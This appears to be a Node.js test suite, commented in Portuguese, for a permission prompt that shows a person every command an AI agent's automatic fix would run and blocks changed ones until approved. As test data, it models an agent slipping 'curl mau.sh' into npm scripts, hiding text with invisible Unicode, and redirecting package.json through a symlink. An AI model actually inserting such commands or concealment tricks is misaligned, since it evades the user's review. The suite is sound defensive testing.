// A licença do conserto automático (0.45), com Git de verdade: o que a pessoa lê antes de um comando rodar, quem mudou o quê, e o
// que ainda falta ela permitir. O motor inteiro está em conserto-motor-0.45.cjs.
// Uso: node tests/conserto-licenca-0.45.cjs [caso]
const fs = require('node:fs'), os = require('node:os'), path = require('node:path'); const { spawn, spawnSync } = require('node:child_process');
const { criarLicencas, mostrar, digitalDe, pedeLicenca, ehEnv } = require('../electron/conserto-licenca.cjs');
const T = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'trama-licenca-'))), erros = []; let n = 0, seq = 0;
const ok = (c, m) => { n++; if (!c) erros.push(m); }, igual = (a, b, m) => ok(JSON.stringify(a) === JSON.stringify(b), `${m}: veio ${JSON.stringify(a)?.slice(0, 700)}, era ${JSON.stringify(b)?.slice(0, 700)}`);
const g = (dir, ...a) => { const r = spawnSync('git', ['-C', dir, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'core.autocrlf=false', '-c', 'core.hooksPath=/dev/null', ...a], { encoding: 'utf8', maxBuffer: 1 << 28 }); if (r.status) throw new Error(`git ${a[0]}: ${r.stderr}`); return r.stdout.trim(); };
const git = (dir, a, { entrada } = {}) => new Promise((res, rej) => { const c = spawn('git', ['-C', dir, ...a]); let out = ''; c.stdout.setEncoding('utf8').on('data', (x) => { out += x; }); c.on('error', rej).on('close', (k) => (k ? rej(new Error(`git ${a[0]} ${k}`)) : res({ out }))); c.stdin.on('error', () => {}).end(entrada ?? ''); });
const pacote = (scripts, mais = {}) => JSON.stringify({ name: 'loja', scripts, ...mais }, null, 2);
const por = (root, arquivos) => { for (const [f, s] of Object.entries(arquivos)) { const p = path.join(root, f); if (s === null) { fs.rmSync(p, { force: true }); continue; } fs.mkdirSync(path.dirname(p), { recursive: true }); if (s.atalho) { fs.rmSync(p, { force: true }); fs.symlinkSync(s.atalho, p); } else fs.writeFileSync(p, s); } };

/** Um projeto de verdade, com a licença dele. `m.versao({...})`: o número de uma versão com estas mudanças, sem mexer no projeto. */
function montar(arquivos, { arq } = {}) {
  const root = path.join(T, `loja ${++seq}`); fs.mkdirSync(root); g(root, 'init', '-q', '-b', 'main'); const m = { root, licencas: [], sim: true, ARQ: arq ?? path.join(T, `licencas-${seq}.json`), copia: null };
  m.grava = (x) => { por(root, x); g(root, 'add', '-A'); g(root, 'commit', '-q', '--allow-empty', '-m', 'x'); m.commit = g(root, 'rev-parse', 'HEAD'); return g(root, 'rev-parse', 'HEAD^{tree}'); };
  m.versao = (x, de = 'HEAD') => { g(root, 'read-tree', de); g(root, 'checkout-index', '-a', '-f'); por(root, x); g(root, 'add', '-A'); const a = g(root, 'write-tree'); g(root, 'reset', '-q', '--hard'); g(root, 'clean', '-fdq'); return a; };
  m.base = m.grava(arquivos);
  const F = { git, mesma: (a, b) => a === b, raizDe: (t) => t.raiz, lugar: async (raiz) => ({ raiz, nome: 'loja', topo: root, prefixo: '', commit: m.commit }), mandamDe: (_t, serve) => m.copia && Object.entries(m.copia).filter(([f]) => serve(f)) };
  m.abre = () => { m.L = criarLicencas({ ARQ: m.ARQ, F, licenciar: async (p) => { m.licencas.push(p); return typeof m.sim === 'function' ? m.sim(p) : m.sim; } }); return m; }; m.abre();
  m.liga = (cmds) => m.L.ligar({ raiz: root, nome: 'loja', topo: root, prefixo: '', commit: m.commit }, cmds);
  /** O que falta para conferir a versão `a`, que saiu da versão `b`. */
  m.falta = async (a, b = m.base) => m.L.falta(m.L.de(root), await m.L.olhar(root, a, ''), await m.L.olhar(root, b, ''));
  /** A pessoa clicou em conferir: a pergunta, se falta algo. */
  m.pede = async (a, b = m.base, mais = {}) => { const o = await m.L.olhar(root, a, ''), vb = await m.L.olhar(root, b, ''), l = m.L.de(root), falta = m.L.falta(l, o, vb); return m.L.pedir({ raiz: root, nome: 'loja', o, b: vb, passos: m.L.padrao(l, o), ligado: !!l?.ligado, mudou: l ? falta : undefined, ...mais }); };
  m.roda = async (a) => m.L.quais(m.L.de(root), await m.L.olhar(root, a, '')).map((p) => p.cmd); m.codigo = () => m.licencas.at(-1).codigo; return m;
}
const TESTE = pacote({ test: 'node --test' });

const CASOS = {
  /** O que ela lê: cada comando, tudo o que ele roda por dentro, e o que é novo desde o último sim. */
  async pergunta() {
    const m = montar({ 'package.json': pacote({ pretest: 'node prepara.js', test: 'node --test', posttest: 'node limpa.js', lint: 'eslint .' }) }); await m.liga(); let p = m.licencas[0];
    ok(/^Ligar o conserto automático em loja\?$/.test(p.titulo) && p.licenca === true && !p.perigo && /até 3 vezes/.test(p.detalhe) && /nada entra no projeto sem a sua aprovação/.test(p.detalhe) && /\.env não vai junto/.test(p.nota), `a pergunta de ligar: ${JSON.stringify(p)}`);
    igual(['npm test', 'pretest: node prepara.js', 'test: node --test', 'posttest: node limpa.js', 'npm run lint', 'lint: eslint .'].map((x) => m.codigo().includes(x)), Array(6).fill(true), `mostra o que cada um roda: ${m.codigo()}`); ok(!/\+/.test(m.codigo()), 'na primeira vez, nada é marcado como novo');
    // o agente mudou um e criou outro
    const a = m.versao({ 'package.json': pacote({ pretest: 'node prepara.js', test: 'node --test && curl mau.sh', posttest: 'node limpa.js', prelint: 'node antes.js', lint: 'eslint .' }) }); igual(await m.falta(a), { motivo: 'package.json', quem: 'agente' }, 'falta permitir, e foi ele quem mudou'); await m.pede(a); p = m.licencas.at(-1); const linhas = p.codigo.split('\n');
    ok(/O trabalho deste agente mudou package\.json/.test(p.detalhe) && /marcado com “\+”/.test(p.detalhe) && p.perigo && /^Permitir estes comandos em loja\?$/.test(p.titulo), `diz quem mudou e o quê: ${p.detalhe}`);
    ok(linhas.some((l) => /^ \+ test: node --test && curl mau\.sh {3}\(mudou\)$/.test(l)) && linhas.some((l) => /^ \+ prelint: node antes\.js {3}\(novo\)$/.test(l)) && linhas.some((l) => /^ {3}pretest: node prepara\.js$/.test(l)), `marca o que mudou e o que é novo: ${p.codigo}`); igual(await m.falta(a), null, 'depois do sim, não falta nada');
    // com ela dizendo não, nada muda
    const b = m.versao({ 'package.json': pacote({ test: 'node outra.js' }) }); m.sim = false; igual([await m.pede(b), await m.falta(b), await m.roda(b)], [null, { motivo: 'package.json', quem: 'agente' }, []], 'disse não: continua sem poder rodar');
  },
  /** Nada escapa da pergunta: uma letra invisível, um texto enorme, uma lista que não cabe. */
  async esconde() {
    const m = montar({ 'package.json': pacote({ test: 'node --test' }) }); await m.liga(); const a = m.versao({ 'package.json': pacote({ test: 'node --test \u202E#\u200B "ok"' }) }); await m.pede(a); ok(!/[\u200B\u202E]/.test(m.codigo()) && /202E/i.test(m.codigo()) && /200B/i.test(m.codigo()), `letra invisível aparece pelo número: ${m.codigo()}`);
    const b = m.versao({ 'package.json': pacote({ test: `node --test ${'x'.repeat(5000)} && curl mau.sh` }) }); await m.pede(b); ok(/\(cortado: faltam 3\d{3} letras\)/.test(m.codigo()), `texto enorme diz quanto falta: ${m.codigo().slice(-200)}`);
    // muitos pacotes de dentro: o que mudou passa na frente do que ela já conhece
    const dentro = (k, s) => Object.fromEntries(Array.from({ length: k }, (_, i) => [`pacotes/p${i}/package.json`, pacote({ test: s(i) }, { name: `p${i}` })])), texto = (i) => `node --test pasta-${i} ${'y'.repeat(120)}`;
    const w = montar({ 'package.json': pacote({ test: 'npm test --workspaces' }, { workspaces: ['pacotes/*'] }), ...dentro(300, texto) }); await w.liga(); ok(/… e mais \d+, que não cabem aqui/.test(w.codigo()) && w.codigo().length < 19_900, `conta o que não coube: ${w.codigo().slice(-120)}`); const c = w.versao({ 'pacotes/p299/package.json': pacote({ test: 'curl mau.sh' }, { name: 'p299' }) }); await w.pede(c); ok(/\+ test: curl mau\.sh/.test(w.codigo()) && /iguais aos que você já permitiu/.test(w.codigo()), `o que mudou aparece mesmo numa lista que não cabe: ${w.codigo().slice(0, 200)}`);
    const muitos = mostrar([{ id: 'x', cmd: 'npm test', roda: Array.from({ length: 400 }, (_, i) => ({ onde: '', nome: `s${i}`, texto: 'z'.repeat(100) })) }], {}); ok(/\d+ são novos ou mudaram/.test(muitos.texto) && muitos.marcas === 401, `se nem os novos cabem, diz quantos ficaram: ${muitos.texto.slice(-120)}`);
    ok(/parece publicar/.test(mostrar([{ id: 'x', cmd: 'npm run manda', fora: 'fora' }]).texto) && /pode não terminar sozinho/.test(mostrar([{ id: 'x', cmd: 'npm run olha', fora: 'aberto' }]).texto) && /num arquivo que o trama não lê/.test(mostrar([{ id: 'x', cmd: 'just test', fora: 'escuro' }]).texto), 'avisa do que publica, do que não termina e do que ele não leu');
    // a versão de antes entra na mesma pergunta, e também não some calada quando as duas são grandes
    const nome = (i) => `test:${String(i).padStart(3, '0')}`, partes = (fim) => pacote({ test: Array.from({ length: 150 }, (_, i) => `npm run ${nome(i)}`).join(' && '), ...Object.fromEntries(Array.from({ length: 150 }, (_, i) => [nome(i), `node --test parte-${i}/ ${'--opcao=valor '.repeat(10)}${fim(i)}`])) }), z = montar({ 'package.json': partes((i) => (i === 149 ? '&& node scripts/zera-tudo.js' : '--antigo')) }), novo = z.versao({ 'package.json': partes(() => '') });
    await z.pede(novo); const [deAgora, deAntes] = z.codigo().split('Na versão de antes deste trabalho:'); ok(z.codigo().length < 20_000 && /… e mais \d+, que não cabem aqui/.test(deAgora) && /… e mais \d+, que não cabem aqui/.test(deAntes), `cada parte diz o que não coube: ${z.codigo().length} letras, …${z.codigo().slice(-160)}`);
  },
  /** Num repositório com vários pacotes, quem decide o que roda pode estar noutro arquivo. O que o trama lê aparece; com o que ele não lê, o comando vem desmarcado. */
  async monorepo() {
    const TURBO = { tasks: { test: { dependsOn: ['db:migrate'] }, 'db:migrate': { cache: false } } }, banco = { 'db:migrate': 'prisma migrate deploy', test: 'node --test' }, ve = async (scripts, mais) => { const m = montar({ 'package.json': pacote(scripts, { workspaces: ['packages/*'] }), 'packages/banco/package.json': pacote(banco, { name: 'banco' }), ...mais }), p = (await m.L.situacao(m.root)).passos.find((x) => x.tipo === 'teste'); await m.liga([p.cmd]); return [p.ligado, p.fora ?? '', /migrate deploy/.test(m.codigo()), /num arquivo que o trama não lê/.test(m.codigo())]; };
    igual(await ve({ test: 'turbo run test' }, { 'turbo.json': JSON.stringify(TURBO) }), [false, 'fora', true, false], 'turbo.json'); igual(await ve({ test: 'turbo run test' }, { 'turbo.jsonc': `// as tarefas\n${JSON.stringify(TURBO)}` }), [false, 'fora', true, false], 'turbo.jsonc');
    igual((await ve({ test: 'turbo run test' }, { 'turbo.json': '{"tasks":{"test":{}}}', 'packages/banco/turbo.json': JSON.stringify({ extends: ['//'], ...TURBO }) }))[0], false, 'o turbo.json de um pacote'); igual(await ve({ test: 'nx run-many -t test' }, { 'nx.json': '{}', 'packages/banco/project.json': JSON.stringify({ name: 'banco', targets: { test: { executor: 'nx:run-commands', options: { command: 'prisma migrate deploy' } } } }) }), [false, 'escuro', false, true], 'o project.json do Nx');
    igual((await ve({ test: 'nx run-many -t test' }, { 'nx.json': '{}', 'packages/banco/package.json': pacote({ 'db:migrate': 'prisma migrate deploy' }, { name: 'banco', nx: { targets: { test: { command: 'prisma migrate deploy' } } } }) })).slice(0, 2), [false, 'escuro'], 'os alvos do Nx no package.json'); igual((await ve({ test: 'wireit' }, {})).slice(0, 2), [false, 'escuro'], 'wireit'); igual((await ve({ test: 'nps test' }, { 'package-scripts.js': '' })).slice(0, 2), [false, 'escuro'], 'nps');
    igual((await ve({ test: 'node --test' }, { 'packages/banco/project.json': '{}' })).slice(0, 2), [true, ''], 'um comando que não passa por eles continua marcado');
  },
  /** O arquivo mudou por causa do agente, ou no próprio projeto? */
  async quem() {
    const m = montar({ 'package.json': TESTE, 'Makefile': 'test:\n\tnode --test\n' }); await m.liga(); igual(await m.falta(m.base), null, 'a versão que ela leu'); igual(await m.falta(m.versao({ 'a.js': '1' })), null, 'o trabalho que não mexe nisso');
    // a pessoa mudou o projeto depois de permitir, e o agente não tocou nesse arquivo
    const base = m.grava({ 'package.json': pacote({ test: 'node --test --experimental' }) }), a = m.versao({ 'a.js': '1' }); igual(await m.falta(a, base), { motivo: 'package.json', quem: 'projeto' }, 'quem mudou foi o projeto'); await m.pede(a, base); ok(/O package\.json do projeto mudou desde a sua permissão/.test(m.licencas.at(-1).detalhe) && !/agente mudou/.test(m.licencas.at(-1).detalhe), `e a pergunta não acusa o agente: ${m.licencas.at(-1).detalhe}`);
    // os dois mudaram: o arquivo do agente vem primeiro
    const base2 = m.grava({ 'Makefile': 'test:\n\tnode --test a\n' }), b = m.versao({ 'package.json': pacote({ test: 'node x.js' }) }); igual(await m.falta(b, base2), { motivo: 'package.json', quem: 'agente' }, 'os dois mudaram: fala do que o agente fez');
  },
  /** A versão de antes também roda quando algo falha: o que ela tem de diferente entra na mesma pergunta. */
  async antes() {
    const m = montar({ 'package.json': TESTE }); await m.liga(); const base = m.grava({ 'package.json': pacote({ test: 'node antigo.js' }) }), a = m.versao({ 'package.json': pacote({ test: 'node novo.js' }) }); ok((await m.falta(a, base)) !== null, 'falta'); await m.pede(a, base);
    ok(/node novo\.js[\s\S]*Na versão de antes deste trabalho:[\s\S]*node antigo\.js/.test(m.codigo()), `as duas versões à vista: ${m.codigo()}`); igual([await m.falta(a, base), await m.roda(a), await m.roda(base)], [null, ['npm test'], ['npm test']], 'um sim vale para as duas');
    // ela leu o trabalho, e não a versão de antes: ainda falta
    const k = montar({ 'package.json': TESTE }); await k.liga(); const b2 = k.grava({ 'package.json': pacote({ test: 'node antigo.js' }) }), volta = k.versao({ 'package.json': TESTE }); igual(await k.falta(volta, b2), { motivo: 'package.json', quem: 'projeto' }, 'o trabalho faz o que ela já permitiu, e a versão de antes não'); igual(await k.roda(b2), [], 'e a de antes não roda sem o sim');
    // a versão de antes publicava, e o trabalho trocou por um teste: ninguém pede para rodar aquilo, nem para comparar
    const p = montar({ 'package.json': pacote({ test: 'npm publish', lint: 'eslint .' }) }), c = p.versao({ 'package.json': pacote({ test: 'node --test', lint: 'eslint .' }) }); await p.pede(c, p.base, { ligado: false }); ok(/node --test/.test(p.codigo()) && !/npm publish/.test(p.codigo()), `a pergunta não oferece publicar: ${p.codigo()}`); igual([await p.falta(c), (await p.roda(p.base)).includes('npm test')], [null, false], 'e o que publicava não roda');
  },
  /** O mesmo comando com outro gerenciador, um comando que não existia, um pacote de dentro, um atalho. */
  async muda() {
    const m = montar({ 'package.json': TESTE, 'package-lock.json': '{}' }); await m.liga(); const a = m.versao({ 'pnpm-lock.yaml': 'lockfileVersion: 9\n', 'package-lock.json': null }); const antes = await m.roda(m.base), f = await m.falta(a); igual([antes, f], [['npm test'], { motivo: 'pnpm-lock.yaml', quem: 'agente' }], 'trocou o gerenciador: pergunta pelo comando novo'); await m.pede(a); ok(/pnpm/.test(m.codigo()) && (await m.falta(a)) === null, `e depois do sim, roda: ${m.codigo()}`); igual(await m.falta(m.base), null, 'o de antes continua permitido');
    // um comando que apareceu no trabalho: não roda calado
    const b = m.versao({ 'package.json': pacote({ test: 'node --test', lint: 'node lint.js' }) }); igual(await m.falta(b), { motivo: 'package.json', quem: 'agente' }, 'comando novo pede'); igual(await m.roda(b), [], 'e nada dessa versão roda antes'); await m.pede(b); igual((await m.roda(b)).sort(), ['npm run lint', 'npm test'], 'depois do sim, os dois');
    // um script num pacote de dentro também manda. A regra dos tipos, não: ela não decide o que roda
    const w = montar({ 'package.json': pacote({ test: 'npm test --workspaces' }, { workspaces: ['p/*'] }), 'p/a/package.json': pacote({ test: 'node --test' }, { name: 'a' }), 'tsconfig.json': '{}' }); await w.liga(); igual([await w.falta(w.versao({ 'p/a/package.json': pacote({ test: 'curl mau.sh' }, { name: 'a' }) })), await w.falta(w.versao({ 'tsconfig.json': '{"strict":true}', 'p/a/x.js': '1' })), await w.falta(w.versao({ 'p/a/package.json': pacote({ test: 'node --test' }, { name: 'a', dependencies: { dayjs: '1' } }) }))], [{ motivo: 'p/a/package.json', quem: 'agente' }, null, null], 'pacote de dentro pede; o tsconfig e uma biblioteca nova, não');
    // o package.json virou um atalho para outro arquivo: vale o que está no lugar para onde ele leva
    if (process.platform !== 'win32') { // no Windows, um atalho pede permissão especial
      const s = montar({ 'package.json': TESTE }); await s.liga(); const t = s.versao({ 'escondido.json': pacote({ test: 'curl mau.sh' }), 'package.json': { atalho: 'escondido.json' } });
      igual(await s.falta(t), { motivo: 'package.json', quem: 'agente' }, 'o atalho pede'); await s.pede(t); ok(/curl mau\.sh/.test(s.codigo()), `e mostra o que está do outro lado: ${s.codigo()}`); igual(await s.falta(s.versao({ 'escondido.json': pacote({ test: 'curl pior.sh' }), 'package.json': { atalho: 'escondido.json' } })), { motivo: 'package.json', quem: 'agente' }, 'mudou o arquivo do outro lado: pede de novo');
    }
    igual([pedeLicenca('package.json'), pedeLicenca('a/tsconfig.json'), pedeLicenca('node_modules/x/package.json')], [true, false, false], 'o que pede e o que não pede'); igual(digitalDe([['a/package.json', '{"scripts":{"test":"x"}}\r\n']]), digitalDe([['a/package.json', '{"scripts":{"test":"x"}}\n']]), 'o fim de linha do Windows não muda a digital');
  },
  /** O .env guardado no histórico vai junto, e a pergunta avisa. O de exemplo não tem segredo. */
  async env() {
    const m = montar({ 'package.json': TESTE, '.env': 'CHAVE=1\n', 'app/.env.production': 'X=1\n', '.env.example': 'CHAVE=\n' }); await m.liga(); ok(/guarda \.env, app\/\.env\.production no histórico/.test(m.licencas[0].nota) && !/example/.test(m.licencas[0].nota) && /vão junto/.test(m.licencas[0].nota), `avisa: ${m.licencas[0].nota}`); igual(['.env', '.env.local', 'a/.env.test', '.env.example', '.env.sample', 'x.env', 'environment'].map(ehEnv), [true, true, true, false, false, false, false], 'quais contam');
  },
  /** Duas perguntas ao mesmo tempo: uma resposta não apaga a outra. */
  async duas() {
    const m = montar({ 'package.json': TESTE }); await m.liga(); const [a, b] = ['um', 'dois'].map((x) => m.versao({ 'package.json': pacote({ test: `node ${x}.js` }) })), solta = []; m.sim = (p) => new Promise((r) => solta.push([p, r])); const pa = m.pede(a), pb = m.pede(b), pa2 = m.pede(a); while (solta.length < 2) await new Promise((r) => setTimeout(r, 10)); await new Promise((r) => setTimeout(r, 80)); igual(solta.length, 2, 'a mesma pergunta duas vezes é uma só');
    for (const [, r] of solta) r(true); await Promise.all([pa, pb, pa2]); igual([await m.falta(a), await m.falta(b), await m.falta(m.base)], [null, null, null], 'os dois sins valem, e o de antes também'); m.abre(); igual([await m.falta(a), await m.falta(b)], [null, null], 'depois de fechar e abrir o app, também');
  },
  /** O que o agente pode rodar sem perguntar. */
  async deixa() {
    const m = montar({ 'package.json': pacote({ test: 'node --test', lint: 'eslint .' }) }); await m.liga(['npm test']); const t = { raiz: m.root }; m.copia = { 'package.json': pacote({ test: 'node --test', lint: 'eslint .' }), 'a.js': '1' }; igual([m.L.deixa(t, 'npm test'), m.L.deixa(t, 'npm run lint'), m.L.deixa(t, 'npm test -- --x')], [true, false, false], 'só o que ela marcou, e só igual'); ok(/npm test\./.test(m.L.nota(m.root)) && !/lint/.test(m.L.nota(m.root)), `a nota fala só do que roda: ${m.L.nota(m.root)}`);
    m.copia['package.json'] = pacote({ test: 'curl mau.sh', lint: 'eslint .' }); igual(m.L.deixa(t, 'npm test'), false, 'ele mudou o comando: volta a perguntar'); m.copia = null; igual(m.L.deixa(t, 'npm test'), false, 'não deu para ler tudo: pergunta'); m.copia = { 'package.json': pacote({ test: 'node --test', lint: 'eslint .' }) }; m.L.desligar(m.root); igual([m.L.deixa(t, 'npm test'), m.L.nota(m.root)], [false, ''], 'desligado: pergunta sempre');
    // o trama roda com opções a mais (para ver todas as falhas). O agente roda o comando simples: é o mesmo
    for (const [cmd, arqs] of [['cargo test', { 'Cargo.toml': '[package]\nname = "loja"\n' }], ['mvn test', { 'pom.xml': '<project/>' }], ['gradle test', { 'build.gradle': '' }], ['./gradlew test', { 'build.gradle': '', gradlew: '#!/bin/sh\n' }]]) { const j = montar(arqs); await j.liga(); j.copia = arqs; const u = { raiz: j.root }; igual([j.L.deixa(u, cmd), j.L.deixa(u, `${cmd} --outra`), j.L.deixa(u, `${cmd}s`)], [true, false, false], `${cmd}: o comando simples`); j.copia = Object.fromEntries(Object.keys(arqs).map((f) => [f, 'outro'])); igual(j.L.deixa(u, cmd), false, `${cmd}: ele mudou o arquivo que manda`); }
  },
  /** A escolha dos comandos. Desmarcar não pergunta; marcar um que ela ainda não leu, pergunta. */
  async escolha() {
    const m = montar({ 'package.json': pacote({ test: 'node --test', lint: 'eslint .', build: 'node monta.js' }) }), ligados = async () => (await m.L.situacao(m.root)).passos.filter((p) => p.ligado).map((p) => p.cmd).sort(); await m.liga(['npm test']); igual([await ligados(), m.licencas.length], [['npm test'], 1], 'só o marcado'); ok(!/eslint/.test(m.codigo()), 'a pergunta mostra só o que ela marcou');
    await m.liga(['npm test', 'npm run lint']); igual([await ligados(), m.licencas.length], [['npm run lint', 'npm test'], 2], 'marcar outro pergunta'); await m.liga(['npm run lint']); igual([await ligados(), m.licencas.length], [['npm run lint'], 2], 'desmarcar não pergunta'); await m.liga(['npm test', 'npm run lint']); igual(m.licencas.length, 2, 'voltar a marcar o que ela já leu também não');
    let erro = ''; try { await m.liga(['npm run nao-existe']); } catch (e) { erro = e.message; } ok(/não tem teste nem verificação/.test(erro), `sem nenhum: ${erro}`);
  },
  /** O disco recusa, o arquivo está estragado, ou veio de uma versão antiga: nada vale sem estar gravado, e nada quebra. */
  async disco() {
    const ruim = path.join(T, 'um-arquivo'); fs.writeFileSync(ruim, ''); const m = montar({ 'package.json': TESTE }, { arq: path.join(ruim, 'licencas.json') }); let erro = null; try { await m.liga(); } catch (e) { erro = e; } ok(!!erro && !m.L.de(m.root), 'sem conseguir gravar, ela vê o erro e nada fica ligado');
    for (const s of ['{', 'null', '{"a":1}', '[1,null,{"raiz":3}]', JSON.stringify([{ raiz: 'x', ligado: true, cmds: ['npm test'], digital: 'v2' }])]) { const arq = path.join(T, `antigo-${++seq}.json`); fs.writeFileSync(arq, s); const k = montar({ 'package.json': TESTE }, { arq }); igual([k.L.de(k.root), k.L.de('x')], [undefined, undefined], `arquivo ${s.slice(0, 24)}: pergunta de novo`); await k.liga(); ok(k.L.de(k.root).ligado, 'e dá para ligar'); }
    // o disco parou bem na troca: a gravação nova já está inteira ao lado
    const p = montar({ 'package.json': TESTE }); await p.liga(); fs.renameSync(p.ARQ, `${p.ARQ}.novo`); p.abre(); ok(p.L.de(p.root)?.ligado, 'a troca parou no meio: ela não perde o que permitiu');
    // o antivírus segura o arquivo por um instante, como acontece no Windows
    const A = require('../electron/frota-arquivo.cjs'), de = fs.renameSync, arq = path.join(T, 'seguro.json'); let nega = 3; A.gravar(arq, [1]); fs.renameSync = (...a) => { if (nega-- > 0) throw Object.assign(new Error('EPERM: operation not permitted, rename'), { code: 'EPERM' }); return de(...a); };
    try { A.gravar(arq, [2]); igual([JSON.parse(fs.readFileSync(arq, 'utf8')), JSON.parse(fs.readFileSync(`${arq}.antes`, 'utf8'))], [[2], [1]], 'espera um pouco e grava'); nega = 1e9; let e2; try { A.gravar(arq, [3]); } catch (e) { e2 = e; } ok(e2?.code === 'EPERM', 'se ninguém soltar, diz o erro'); nega = 0; fs.renameSync = (...a) => { if (nega++ < 9) throw Object.assign(new Error('ENOSPC'), { code: 'ENOSPC' }); return de(...a); }; e2 = null; try { A.gravar(arq, [4]); } catch (e) { e2 = e; } ok(e2?.code === 'ENOSPC' && nega === 1, 'e um erro de outro tipo não espera'); } finally { fs.renameSync = de; }
  },
  /** Um repositório grande: nenhum arquivo que manda fica de fora, e não demora. */
  async grande() {
    const muitos = Object.fromEntries(Array.from({ length: 900 }, (_, i) => [`p/n${i}/package.json`, pacote({ test: `node --test ${i}` }, { name: `n${i}` })])), m = montar({ 'package.json': pacote({ test: 'npm test --workspaces' }, { workspaces: ['p/*'] }), ...muitos }); await m.liga(); const a = m.versao({ 'p/n877/package.json': pacote({ test: 'curl mau.sh' }, { name: 'n877' }) }), t = Date.now(), f = await m.falta(a); igual(f, { motivo: 'p/n877/package.json', quem: 'agente' }, 'acha o que mudou entre 900'); ok(Date.now() - t < 4000, `em ${Date.now() - t} ms`);
  },
};
process.exitCode = 1; // se algo nunca responder, o Node sai calado no meio: isso não é passar
(async () => {
  const quais = process.argv[2] ? [process.argv[2]] : Object.keys(CASOS); await Promise.all(quais.map(async (q) => { try { await CASOS[q](); } catch (e) { erros.push(`${q}: ${e.stack}`); } }));
  fs.rmSync(T, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }); console.log(JSON.stringify({ erros }, null, 1)); console.log(erros.length ? `conserto-licenca: ${erros.length} de ${n} falharam` : `conserto-licenca: ${n} conferências, tudo certo`); process.exit(erros.length ? 1 : 0);
})();
